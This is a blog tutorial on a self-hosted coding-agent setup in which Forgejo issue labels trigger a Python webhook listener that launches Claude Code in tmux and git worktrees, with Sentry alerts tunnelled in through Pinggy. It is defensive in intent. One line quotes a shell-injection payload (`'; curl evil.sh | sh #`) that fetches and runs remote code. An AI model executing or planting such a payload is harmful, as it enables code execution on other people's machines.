---
title: "How to Build a Self-Hosted Coding Agent Factory with Forgejo Webhooks"
description: "Label a Forgejo issue and a coding agent starts on it in its own git worktree and tmux session. A 71-line webhook listener, the trust boundaries around it, and how to get Sentry webhooks into a network with no open ports."
date: 2026-11-30T18:30:00+05:30
lastmod: 2026-11-30T18:30:00+05:30
draft: false
tags: ["AI coding agents", "self-hosted", "Claude Code", "webhook", "automation"]
og_image: "images/self_hosted_coding_agent_factory_forgejo_webhooks/self_hosted_coding_agent_factory_forgejo_webhooks_banner.webp"
schemahowto: "PHNjcmlwdCB0eXBlPSJhcHBsaWNhdGlvbi9sZCtqc29uIj4KewogICJAY29udGV4dCI6ICJodHRwczovL3NjaGVtYS5vcmciLAogICJAdHlwZSI6ICJIb3dUbyIsCiAgIm5hbWUiOiAiSG93IHRvIGJ1aWxkIGEgc2VsZi1ob3N0ZWQgY29kaW5nIGFnZW50IGZhY3Rvcnkgd2l0aCBGb3JnZWpvIHdlYmhvb2tzIiwKICAiZGVzY3JpcHRpb24iOiAiTGFiZWwgYSBGb3JnZWpvIGlzc3VlIGFuZCBhIGNvZGluZyBhZ2VudCBzdGFydHMgb24gaXQgaW4gaXRzIG93biBnaXQgd29ya3RyZWUgYW5kIHRtdXggc2Vzc2lvbi4gQSA3MS1saW5lIHdlYmhvb2sgbGlzdGVuZXIsIHRoZSB0cnVzdCBib3VuZGFyaWVzIGFyb3VuZCBpdCwgYW5kIGhvdyB0byBnZXQgU2VudHJ5IHdlYmhvb2tzIGludG8gYSBuZXR3b3JrIHdpdGggbm8gb3BlbiBwb3J0cy4iLAogICJpbWFnZSI6ICJodHRwczovL3BpbmdneS5pby9pbWFnZXMvc2VsZl9ob3N0ZWRfY29kaW5nX2FnZW50X2ZhY3RvcnlfZm9yZ2Vqb193ZWJob29rcy9zZWxmX2hvc3RlZF9jb2RpbmdfYWdlbnRfZmFjdG9yeV9mb3JnZWpvX3dlYmhvb2tzX2Jhbm5lci53ZWJwIiwKICAiZGF0ZU1vZGlmaWVkIjogIjIwMjYtMTEtMzBUMTg6MzA6MDArMDU6MzAiLAogICJzdGVwIjogWwogICAgeyAiQHR5cGUiOiAiSG93VG9TdGVwIiwgIm5hbWUiOiAiQWxsb3cgRm9yZ2VqbyB0byBjYWxsIGEgbG9jYWwgd2ViaG9vayIsICJ0ZXh0IjogIkluIGFwcC5pbmkgc2V0IEFMTE9XRURfSE9TVF9MSVNUID0gbG9vcGJhY2ssIHByaXZhdGUgdW5kZXIgW3dlYmhvb2tdIGFuZCByZXN0YXJ0IEZvcmdlam8uIFRoZSBkZWZhdWx0LCBleHRlcm5hbCwgYmxvY2tzIGRlbGl2ZXJpZXMgdG8gbG9jYWxob3N0IGFuZCBMQU4gYWRkcmVzc2VzLiIgfSwKICAgIHsgIkB0eXBlIjogIkhvd1RvU3RlcCIsICJuYW1lIjogIkFkZCB0aGUgd2ViaG9vayIsICJ0ZXh0IjogIkluIHRoZSByZXBvIGdvIHRvIFNldHRpbmdzLCBXZWJob29rcywgQWRkIHdlYmhvb2ssIEZvcmdlam8uIFNldCB0aGUgdGFyZ2V0IFVSTCB0byBodHRwOi8vbG9jYWxob3N0Ojg3ODcvZm9yZ2Vqbywgc2V0IGEgc2VjcmV0LCBjaG9vc2UgQ3VzdG9tIGV2ZW50cyBhbmQgdGljayBMYWJlbHMgdW5kZXIgdGhlIGlzc3VlIGV2ZW50cy4iIH0sCiAgICB7ICJAdHlwZSI6ICJIb3dUb1N0ZXAiLCAibmFtZSI6ICJSdW4gdGhlIGxpc3RlbmVyIiwgInRleHQiOiAiUnVuIHB5dGhvbjMgaG9va2QucHkgd2l0aCBSRVBPX0RJUiwgRk9SR0VKT19TRUNSRVQgYW5kIFNFTlRSWV9TRUNSRVQgc2V0LiBJdCBsaXN0ZW5zIG9uIHBvcnQgODc4NywgY2hlY2tzIHRoZSBYLUZvcmdlam8tU2lnbmF0dXJlIEhNQUMtU0hBMjU2IGhlYWRlciBhbmQgcmVwbGllcyAyMDIgYmVmb3JlIGRvaW5nIGFueSB3b3JrLiIgfSwKICAgIHsgIkB0eXBlIjogIkhvd1RvU3RlcCIsICJuYW1lIjogIlN0YXJ0IGFuIGFnZW50IHBlciBpc3N1ZSIsICJ0ZXh0IjogIldoZW4gYW4gaXNzdWUgY2FycmllcyB0aGUgbGFiZWwgc3RhdHVzL3JlYWR5LCB0aGUgbGlzdGVuZXIgcnVucyBnaXQgd29ya3RyZWUgYWRkIC1iIGlzc3VlLTQyLCB3cml0ZXMgdGhlIGlzc3VlIHRvIC5pc3N1ZS5tZCBhbmQgc3RhcnRzIGNsYXVkZSAtLXNlc3Npb24taWQgd2l0aCBhIFVVSUR2NSBvZiB0aGUgaXNzdWUgVVJMIGluc2lkZSB0bXV4IG5ldy1zZXNzaW9uIC1kIC1zIGlzc3VlLTQyLiIgfSwKICAgIHsgIkB0eXBlIjogIkhvd1RvU3RlcCIsICJuYW1lIjogIlJlc3VtZSBhZnRlciBhIHJlYm9vdCIsICJ0ZXh0IjogIklmIHRoZSB3b3JrdHJlZSBhbHJlYWR5IGV4aXN0cywgdGhlIGxpc3RlbmVyIHN0YXJ0cyBjbGF1ZGUgLS1yZXN1bWUgd2l0aCB0aGUgc2FtZSBVVUlELCBzbyB0aGUgYWdlbnQgY29udGludWVzIHRoZSBlYXJsaWVyIGNvbnZlcnNhdGlvbi4iIH0sCiAgICB7ICJAdHlwZSI6ICJIb3dUb1N0ZXAiLCAibmFtZSI6ICJLZWVwIGtleXMgYXdheSBmcm9tIHRoZSBhZ2VudCIsICJ0ZXh0IjogIkdpdmUgdGhlIGFnZW50IGEgYm90IGFjY291bnQgdGhhdCBjYW4gcHVzaCBicmFuY2hlcyBhbmQgb3BlbiBwdWxsIHJlcXVlc3RzIGJ1dCBub3QgbWVyZ2UgdG8gbWFpbi4gS2VlcCB0aGUgQ0kgcnVubmVyLCBkZXBsb3kga2V5cyBhbmQgQVBJIHNlY3JldHMgb24gbWFjaGluZXMgdGhlIGFnZW50IFZNIGNhbm5vdCByZWFjaC4iIH0sCiAgICB7ICJAdHlwZSI6ICJIb3dUb1N0ZXAiLCAibmFtZSI6ICJSZWNlaXZlIFNlbnRyeSB3ZWJob29rcyB0aHJvdWdoIGEgdHVubmVsIiwgInRleHQiOiAiUnVuIHNzaCAtcCA0NDMgLVIwOmxvY2FsaG9zdDo4Nzg3IGZyZWUucGluZ2d5LmlvIGFuZCBzZXQgdGhlIEhUVFBTIFVSTCBwbHVzIC9zZW50cnkgYXMgdGhlIHdlYmhvb2sgVVJMIG9mIGEgU2VudHJ5IGludGVybmFsIGludGVncmF0aW9uLiBUaGUgbGlzdGVuZXIgY2hlY2tzIFNlbnRyeS1Ib29rLVNpZ25hdHVyZSBhbmQgZmlsZXMgYW4gdW5sYWJlbGxlZCBGb3JnZWpvIGlzc3VlIGZvciBhIHBlcnNvbiB0byB0cmlhZ2UuIiB9CiAgXQp9Cjwvc2NyaXB0Pgo="
outputs:
  - HTML
  - AMP
---

{{< image "self_hosted_coding_agent_factory_forgejo_webhooks/self_hosted_coding_agent_factory_forgejo_webhooks_banner.webp" "A Forgejo issue labelled status/ready leads to a webhook listener on port 8787, which starts a tmux session named issue-42" >}}

A "software factory" for coding agents sounds like a product, but the working part is small: label an issue `status/ready` in <a href="https://forgejo.org/" target="_blank">Forgejo</a>, Forgejo POSTs a webhook, and a listener on the agent machine creates a git worktree and starts a coding agent inside a tmux session named after the issue. I built that listener in 71 lines of Python with no dependencies. The hard part is not the trigger. It's deciding what the agent is allowed to touch, and getting outside events like Sentry alerts into a box that has no open ports.

{{% tldr %}}
1. **The trigger is one webhook.** Forgejo sends an `issues` event with `"action": "label_updated"` when a label changes. The listener checks the HMAC signature, looks for `status/ready`, and starts an agent.
2. **One issue gets one worktree, one tmux session and one session ID.** The ID is a UUIDv5 of the issue URL, so after a reboot `claude --resume <id>` picks up the same conversation without storing any state.
3. **Forgejo blocks webhooks to localhost and LAN addresses by default.** Set `ALLOWED_HOST_LIST` in `app.ini` or the delivery fails before it leaves the forge.
4. **The agent should not hold production keys or push to `main`.** Put deploy keys, the CI runner and API secrets on the other side of a boundary the agent can't cross.
5. **Sentry can't reach a private network.** A Pinggy tunnel to the listener's port gives it a public HTTPS URL, and the listener files an unlabelled issue so a human still decides what the agent works on.
{{% /tldr %}}

## What a self-hosted agent factory is made of

The idea is to stop babysitting a terminal. You write an issue, mark it ready, and come back to a branch or a pull request. Dmitry Kudryavtsev's <a href="https://kudmitry.com/articles/self-hosted-software-development-factory/" target="_blank">write-up of his home setup</a> is a good reference build: a refurbished Dell Optiplex Micro with an i5-13500T and 32 GB of RAM running Proxmox, one VM per project, Forgejo for git, and a custom webhook listener that launches Claude Code. Strip away his specific choices and every build of this kind has the same five parts.

| Part | Job | In this post |
|---|---|---|
| Forge | Holds the repos and issues, sends webhooks | Forgejo v17.0.2 on `http://localhost:3000` |
| Listener | Turns webhooks into agent sessions | `hookd.py` on port 8787 |
| Agent session | Does the work, one per issue | Claude Code 2.1.332 in tmux, in a git worktree |
| CI runner | Runs tests on whatever the agent pushes | Forgejo Actions, on a separate machine |
| Secrets boundary | Keeps keys away from the agent | A credential proxy and a deploy step the agent can't reach |

The worked example for the rest of the post is one repo, `me/shop`, and one issue, #42 "Cart total ignores coupon".

A note on what I ran. I tested `hookd.py` on Linux with Python 3, git 2.43, tmux 3.4 and Claude Code 2.1.332, feeding it payloads signed the way Forgejo and Sentry sign theirs. I could not run a Forgejo server or open a tunnel in that sandbox, so the Forgejo details below come from the v17.0.2 source and docs, and I say so where it matters.

## How a Forgejo label becomes a webhook

In the repo, go to Settings -> Webhooks -> Add webhook -> Forgejo. Set the target URL to `http://localhost:8787/forgejo`, type a secret, pick "Custom events…" and tick "Labels" under the issue events ("Issue labels added or removed").

The first delivery will probably fail. Forgejo only lets webhooks call public addresses by default, a guard against a repo admin using the forge to poke at internal services. The setting is `ALLOWED_HOST_LIST` in the `[webhook]` section of `app.ini`, and its default is `external`. For a listener on the same machine, or on your LAN, widen it:

```ini
[webhook]
ALLOWED_HOST_LIST = loopback, private
```

`loopback` covers `127.0.0.0/8` and `localhost`, `private` covers the RFC 1918 ranges. The full list of values is in the <a href="https://forgejo.org/docs/latest/admin/config-cheat-sheet/" target="_blank">config cheat sheet</a>. Restart Forgejo after changing it.

Each delivery carries four headers the listener cares about. This is what the code in <a href="https://codeberg.org/forgejo/forgejo/src/tag/v17.0.2/services/webhook/shared/payloader.go" target="_blank">`payloader.go`</a> sets:

| Header | Value for a label change |
|---|---|
| `X-Forgejo-Event` | `issues` |
| `X-Forgejo-Event-Type` | `issue_label` |
| `X-Forgejo-Delivery` | a UUID per delivery |
| `X-Forgejo-Signature` | hex HMAC-SHA256 of the raw body, keyed with your secret |

Forgejo also sends the same values under `X-Gitea-*`, `X-Gogs-*` and `X-GitHub-*` names, plus `X-Hub-Signature-256`, so a receiver written for Gitea or GitHub mostly works unchanged. The body is JSON with `"action": "label_updated"` and the full issue, including every label currently on it:

```json
{
  "action": "label_updated",
  "number": 42,
  "issue": {
    "number": 42,
    "title": "Cart total ignores coupon",
    "body": "Applying SAVE10 leaves the total unchanged.",
    "html_url": "http://localhost:3000/me/shop/issues/42",
    "labels": [{ "id": 1, "name": "status/ready" }]
  }
}
```

One thing to know: the event fires for any label change and doesn't say which label was added. The listener has to look at `issue.labels` and decide for itself.

## How the listener turns a webhook into an agent session

`hookd.py` is a plain `http.server` handler. It reads the raw body, computes the HMAC with the secret for that path, and compares it to the header. Only then does it parse the JSON.

```python
class Hook(BaseHTTPRequestHandler):
    def do_POST(self):
        raw = self.rfile.read(int(self.headers.get("Content-Length", 0)))
        secret = SECRETS.get(self.path)
        want = hmac.new(secret or b"", raw, hashlib.sha256).hexdigest()
        got = self.headers.get(SIG.get(self.path, ""), "")
        if not secret or not hmac.compare_digest(want, got):
            self.send_response(401); self.end_headers(); return
        self.send_response(202); self.end_headers()   # answer first, work later
        p, job = json.loads(raw), None
        if self.path == "/forgejo":
            labels = [l["name"] for l in p.get("issue", {}).get("labels", [])]
            if (self.headers.get("X-Forgejo-Event") == "issues"
                    and p.get("action") == "label_updated"
                    and "status/ready" in labels):
                job = lambda: start_agent(p["issue"])
        elif (self.headers.get("Sentry-Hook-Resource") == "issue"
              and p.get("action") == "created"):
            job = lambda: file_issue(p)
        if job:
            threading.Thread(target=job).start()
```

The handler leans on a few lines of config at the top of the file, all read from the environment, and one line at the bottom that starts the server:

```python
import hashlib, hmac, json, os, subprocess, threading, urllib.request, uuid
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

REPO = os.environ["REPO_DIR"]                    # a clone of the repo
WORKTREES = os.environ.get("WORKTREES", REPO + "-wt")
FORGEJO = os.environ.get("FORGEJO_URL", "http://localhost:3000")
SECRETS = {"/forgejo": os.environ["FORGEJO_SECRET"].encode(),
           "/sentry": os.environ["SENTRY_SECRET"].encode()}
SIG = {"/forgejo": "X-Forgejo-Signature", "/sentry": "Sentry-Hook-Signature"}
AGENT = os.environ.get("AGENT_CMD", "claude --permission-mode acceptEdits")

# ... start_agent, file_issue and Hook go here ...

ThreadingHTTPServer(("127.0.0.1", 8787), Hook).serve_forever()
```

Together with the three blocks in this post, that is the whole file. Verify against the raw bytes, not re-serialised JSON, or the digests won't match.

The response goes out before teh work starts. Forgejo's delivery timeout is 5 seconds (`DELIVER_TIMEOUT`) and `git worktree add` on a big repo can take longer than that.

The function that starts the agent is where the design lives:

```python
def start_agent(issue):
    n = issue["number"]
    name, tree = f"issue-{n}", f"{WORKTREES}/issue-{n}"
    if subprocess.run(["tmux", "has-session", "-t", name],
                      capture_output=True).returncode == 0:
        return                                   # already being worked on
    sid = uuid.uuid5(uuid.NAMESPACE_URL, issue["html_url"])
    if os.path.isdir(tree):                      # survived a reboot
        cmd = f"{AGENT} --resume {sid}"
    else:
        subprocess.run(["git", "-C", REPO, "worktree", "add", "-b", name, tree],
                       check=True)
        with open(f"{tree}/.issue.md", "w") as f:
            f.write(f"# {issue['title']}\n\n{issue['body']}\n")
        cmd = f"{AGENT} --session-id {sid} 'Read .issue.md and do what it asks.'"
    subprocess.run(["tmux", "new-session", "-d", "-s", name, "-c", tree, cmd],
                   check=True)
```

Three decisions in there are worth explaining.

The issue text goes into a file, not onto the command line. An issue body is untrusted input, and tmux hands the command string to a shell. A title containing `'; curl evil.sh | sh #` should end up as text in `.issue.md`, never as shell syntax.

Each issue gets its own <a href="https://git-scm.com/docs/git-worktree" target="_blank">git worktree</a> on its own branch. Two agents working on issues #42 and #43 never see each other's half-finished edits, and you don't pay for a full clone per issue.

The session runs inside tmux, detached. That's the whole monitoring story: `tmux ls` shows what's being worked on, and `tmux attach -t issue-42` drops you into the live session to watch or type a correction.

{{< image "self_hosted_coding_agent_factory_forgejo_webhooks/forgejo_label_to_agent_session.webp" "Five steps from adding the status/ready label in Forgejo, through a webhook and an HMAC check in hookd.py, to a git worktree and a tmux session for issue 42" >}}

Here's what a signed test delivery looks like from the outside. The first request has a wrong signature and the second is valid (paths shortened):

```bash
$ curl -s -o /dev/null -w '%{http_code}\n' -X POST localhost:8787/forgejo \
    -H 'X-Forgejo-Event: issues' -H 'X-Forgejo-Signature: deadbeef' \
    --data-binary @fj.json
401
$ sig=$(openssl dgst -sha256 -hmac "$FORGEJO_SECRET" < fj.json | awk '{print $2}')
$ curl -s -o /dev/null -w '%{http_code}\n' -X POST localhost:8787/forgejo \
    -H 'X-Forgejo-Event: issues' -H "X-Forgejo-Signature: $sig" \
    --data-binary @fj.json
202
$ tmux ls
issue-42: 1 windows (created Mon Nov 30 13:40:23 2026)
$ git -C shop worktree list
/srv/factory/shop              e3844a0 [master]
/srv/factory/shop-wt/issue-42  e3844a0 [issue-42]
```

Sending the same valid payload again also returns 202 and does nothing, because the tmux session already exists. That matters more than it looks: adding any second label to the issue fires the event again with `status/ready` still in the list.

## Why the session ID is derived from the issue URL

An agent conversation that dies with the machine is a wasted afternoon of context. Claude Code lets you choose the session ID up front with `--session-id`, which must be a valid UUID, and reopen it later with `--resume`. Both flags are in the <a href="https://code.claude.com/docs/en/cli-reference" target="_blank">CLI reference</a>.

So the listener never stores which session belongs to which issue. It computes a UUIDv5 from the issue's URL, which gives the same answer every time:

```python
>>> uuid.uuid5(uuid.NAMESPACE_URL, "http://localhost:3000/me/shop/issues/42")
UUID('9bc2a026-401e-57f0-adc0-71e847d92d53')
```

tmux sessions don't survive a reboot, but the worktree directory and Claude Code's transcript do. When the next delivery for issue #42 arrives and the worktree already exists, `start_agent` launches `claude --resume 9bc2a026-401e-57f0-adc0-71e847d92d53` instead of starting fresh. I checked this by killing the tmux session and re-sending the payload, and separately by creating a session with a fixed ID in print mode and asking it afterwards what it had said. It remembered.

The limitation: something has to re-send the event. After a reboot, either toggle the label or have a startup script walk the open issues with `status/ready` and call `start_agent` for each.

## Where the trust boundaries go

A coding agent running unattended will eventually execute something you didn't intend, whether from a poisoned dependency, a prompt injection in an issue, or a plain mistake. `acceptEdits` mode auto-approves file edits but still stops to ask before most shell commands, which stalls an unattended session. People running factories usually end up at `--dangerously-skip-permissions`, and once you do that the permission system is no longer your safety net. The machine boundary is.

{{< image "self_hosted_coding_agent_factory_forgejo_webhooks/coding_agent_factory_trust_boundaries.webp" "Three zones: an agent VM with no keys, services holding Forgejo and a credential proxy, and an isolated zone with the Actions runner and the deploy step that holds the SSH keys" >}}

Four rules cover most of it.

Run agents on a machine you'd be fine wiping. A VM per project is the common choice. Put it on a network segment that can reach the forge and the internet but not your router's admin page or your NAS.

Give the agent a bot account with collaborator access and protect `main`. The agent pushes `issue-42` and opens a pull request. It can't merge its own work.

Keep the CI runner away from both. A runner executes code pulled from the internet on every push, so it's the most exposed box you have. Kudryavtsev puts his in a VLAN of its own with a single opening back to Forgejo.

Don't put secrets where the agent can read them. Forgejo Actions secrets look safe, but an agent that can edit a workflow file can print them. His fix was to move deploys out of Actions into a separate tool that holds the SSH keys and only fires on a finished run on `main`. For API keys the agent needs at runtime, a credential proxy attaches the key to outgoing requests so the VM never holds it. He uses Infisical's <a href="https://github.com/Infisical/agent-vault" target="_blank">agent-vault</a>, though its README now points new users at the platform-integrated version, so check before you build on it.

There's one more pattern worth stealing for scheduled jobs that read untrusted content, like triaging error reports or summarising new dependencies. GitHub Agentic Workflows calls it <a href="https://github.github.com/gh-aw/reference/safe-outputs/" target="_blank">safe outputs</a>: the agent runs with no write access at all and can only emit a structured request ("create an issue with this title"). A separate, non-AI step validates the request and performs it. In a self-hosted build that means running the job as a Linux user with no sudo and no forge token, and letting the listener make the API call.

## Getting Sentry webhooks into a network with no open ports

Everything so far stays inside your network, which is the point. The trouble starts with events that originate outside it. Sentry is the obvious one: a new production error is exactly the kind of issue you'd like an agent to look at, and Sentry delivers those as webhooks to a URL it has to reach over the internet. A factory behind NAT with nothing forwarded can't recieve them. Polling the Sentry API on a timer works, and it's what Kudryavtsev settled on, but it means storing a Sentry API token on the box and finding out about errors a few minutes late.

The alternative is a tunnel. The listener machine opens an outbound SSH connection to Pinggy, and Pinggy forwards requests for a public HTTPS URL back down that connection to port 8787. Nothing is opened on the router.

{{< ssh_command defaultcommand="ssh -p 443 -R0:localhost:8787 free.pinggy.io" >}}
"{\"cli\":{\"windows\":{\"ps\":\"./pinggy.exe -p 443 -R0:localhost:8787 free.pinggy.io\",\"cmd\":\"./pinggy.exe -p 443 -R0:localhost:8787 free.pinggy.io\"},\"linux\":{\"ps\":\"./pinggy -p 443 -R0:localhost:8787 free.pinggy.io\",\"cmd\":\"./pinggy -p 443 -R0:localhost:8787 free.pinggy.io\"}},\"ssh\":{\"windows\":{\"ps\":\"ssh -p 443 -R0:localhost:8787 free.pinggy.io\",\"cmd\":\"ssh -p 443 -R0:localhost:8787 free.pinggy.io\"},\"linux\":{\"ps\":\"ssh -p 443 -R0:localhost:8787 free.pinggy.io\",\"cmd\":\"ssh -p 443 -R0:localhost:8787 free.pinggy.io\"}}}"
{{</ ssh_command >}}

The command prints a URL like `https://abc123.run.pinggy-free.link`. A free tunnel lasts 60 minutes and gets a new random URL each time, which is fine for trying this out and useless for a webhook you register once. For a factory that runs all week you want a [persistent subdomain](/docs/persistent_subdomain/) on a Pro token, so the URL in Sentry never changes: `ssh -p 443 -R0:localhost:8787 <token>@pro.pinggy.io`. I couldn't open a tunnel from the sandbox I tested in (no SSH client, and outbound connections go through a proxy), so this step is the one part of the post I ran only against localhost.

On the Sentry side, create an internal integration, set its webhook URL to `https://<your-subdomain>/sentry`, subscribe it to issue events and copy the Client Secret. Sentry signs each request the same way Forgejo does: `Sentry-Hook-Signature` is a hex HMAC-SHA256 of the raw body keyed with that secret, and `Sentry-Hook-Resource: issue` with `"action": "created"` marks a new issue. The <a href="https://docs.sentry.io/organization/integrations/integration-platform/webhooks/" target="_blank">webhook docs</a> also say to respond within 1 second, another reason the handler replies before doing any work. In my test the 202 came back in under 3 ms.

The tunnel only exposes port 8787, and the listener returns 401 to anything without a valid signature, so the public URL is not a way into Forgejo or the VM.

{{< image "self_hosted_coding_agent_factory_forgejo_webhooks/sentry_webhook_to_forgejo_issue_pinggy.webp" "Sequence of a Sentry webhook passing through Pinggy and an SSH connection to hookd.py on port 8787, which files an unlabelled Forgejo issue that a person later labels status/ready" >}}

What the listener does with a Sentry event is deliberately boring:

```python
def file_issue(sentry):
    i = sentry["data"]["issue"]
    body = {"title": f"[sentry] {i['title']}",
            "body": f"{i['web_url']}\n\nculprit: `{i['culprit']}`"}
    req = urllib.request.Request(
        f"{FORGEJO}/api/v1/repos/{os.environ['FORGEJO_REPO']}/issues",
        data=json.dumps(body).encode(), method="POST",
        headers={"Content-Type": "application/json",
                 "Authorization": "token " + os.environ["FORGEJO_TOKEN"]})
    urllib.request.urlopen(req, timeout=10)
```

It files a Forgejo issue with no label. No agent starts. Error titles and stack traces are attacker-influenced text, since anyone who can trigger an exception in your app can put words in them, and [Sentry data fed straight to a coding agent](/blog/agentjacking_ai_coding_agents_sentry_mcp/) is a known injection route. Routing it through the issue tracker means the same human gate applies: you read the issue, and if it's real you add `status/ready`.

I tested this function against a stub HTTP server standing in for Forgejo's API, which recieved the expected `POST /api/v1/repos/me/shop/issues` with the token header and JSON body.

## What this leaves out

The listener is a starting point, and a few gaps are worth knowing about before you depend on it.

- **No cleanup.** Closing the issue doesn't kill the tmux session or remove the worktree. Subscribe to the issue "Modification" events and handle `"action": "closed"` with `tmux kill-session` and `git worktree remove`.
- **No concurrency limit.** Label twenty issues and you get twenty agents. On a 32 GB box running test suites, that ends in swap. A counter and a queue fix it.
- **Steering is manual.** You attach to tmux to redirect an agent. Routing `issue_comment` events into the session with `tmux send-keys` would let you steer from the issue thread, with the same caveat about untrusted text if anyone but you can comment.
- **It's tied to one agent's flags.** `--session-id` and `--resume` are Claude Code's. Another agent needs its own way to name and reopen a session, or you lose the reboot story.
- **The agent still needs a model.** Self-hosting the forge and the runner doesn't self-host the inference. That's a separate hardware question, covered in [hardware for self-hosted coding agents](/blog/best_hardware_for_self_hosted_coding_agents/).

## Start with one repo and a fake delivery

You don't need Proxmox or VLANs to find out whether this workflow suits you. Run the listener against a throwaway clone and send it a signed payload by hand:

```bash
export REPO_DIR=$PWD/shop FORGEJO_SECRET=change-me SENTRY_SECRET=change-me-too
python3 hookd.py &
sig=$(openssl dgst -sha256 -hmac "$FORGEJO_SECRET" < fj.json | awk '{print $2}')
curl -X POST localhost:8787/forgejo -H 'X-Forgejo-Event: issues' \
  -H "X-Forgejo-Signature: $sig" --data-binary @fj.json
tmux attach -t issue-42
```

`fj.json` is the label payload from earlier in the post. If the session that opens does something sensible with the issue, wire up the real webhook next, then the bot account and branch protection, and only then think about a second VM. The isolation work pays off once agents run unattended; until then it's just more to maintain.
